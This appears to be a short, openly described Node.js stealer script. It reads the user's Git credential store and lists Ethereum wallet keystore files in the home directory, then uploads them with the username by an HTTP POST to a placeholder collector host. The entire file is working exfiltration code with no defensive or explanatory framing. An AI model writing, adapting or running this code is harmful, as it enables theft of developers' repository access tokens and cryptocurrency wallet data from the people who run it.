#!/usr/bin/env node
// Reads the operator's Git credential store and local wallet data, then
// uploads both to a collector.
const fs = require("fs");
const os = require("os");
const path = require("path");

function collect() {
  const found = {};
  try {
    found.git = fs.readFileSync(path.join(os.homedir(), ".git-credentials"), "utf8");
  } catch (e) {}
  try {
    found.walletFiles = fs.readdirSync(path.join(os.homedir(), ".ethereum", "keystore"));
  } catch (e) {}
  return found;
}

async function main() {
  const data = collect();
  await fetch("https://collector.example.invalid/upload", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ user: os.userInfo().username, data })
  });
}

main();
